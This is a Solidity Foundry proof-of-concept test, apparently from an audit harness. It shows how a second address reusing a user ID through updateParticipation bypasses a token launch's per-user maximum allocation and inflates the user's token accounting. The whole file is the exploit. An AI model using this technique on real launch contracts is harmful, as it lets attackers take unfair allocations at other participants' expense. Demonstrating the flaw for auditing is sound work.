// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_175_L04_r3 is ExhibitHarness {
    bytes32 internal constant GROUP = keccak256("L04_GROUP");
    bytes32 internal constant USER_ID = keccak256("L04_USER");
    bytes32 internal constant PART_A = keccak256("L04_PART_A");
    bytes32 internal constant PART_B = keccak256("L04_PART_B");

    function exploit() internal override {
        _impact("token_decimals", 18);

        address accountA = user1;
        address relayerB = user2;
        _attacker(relayerB);

        _setupGroup();
        _participateAsA(accountA);
        _updateAsB(relayerB);

        ParticipationInfo memory info = launch.getParticipationInfo(PART_B);
        LaunchGroupSettings memory settings = launch.getLaunchGroupSettings(GROUP);

        assertGt(info.tokenAmount, settings.maxTokenAmountPerUser, "max allocation bypass failed");
        assertEq(
            launch.getUserTokensByLaunchGroup(GROUP, USER_ID),
            1250e18,
            "user token accounting was not inflated by currency delta"
        );
    }

    function _setupGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 0.25e18, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: 3000e18,
            maxTokenAllocation: 10000e18,
            status: LaunchGroupStatus.ACTIVE
        });

        vm.prank(manager);
        launch.createLaunchGroup(GROUP, address(currency), cfg, settings);
    }

    function _participateAsA(address accountA) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            launchParticipationId: PART_A,
            userId: USER_ID,
            userAddress: accountA,
            tokenAmount: 500e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(accountA);
        currency.approve(address(launch), 125e18);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateAsB(address relayerB) private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            prevLaunchParticipationId: PART_A,
            newLaunchParticipationId: PART_B,
            userId: USER_ID,
            userAddress: relayerB,
            tokenAmount: 3500e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(relayerB);
        currency.approve(address(launch), 750e18);
        launch.updateParticipation(req, sig);
        vm.stopPrank();
    }
}
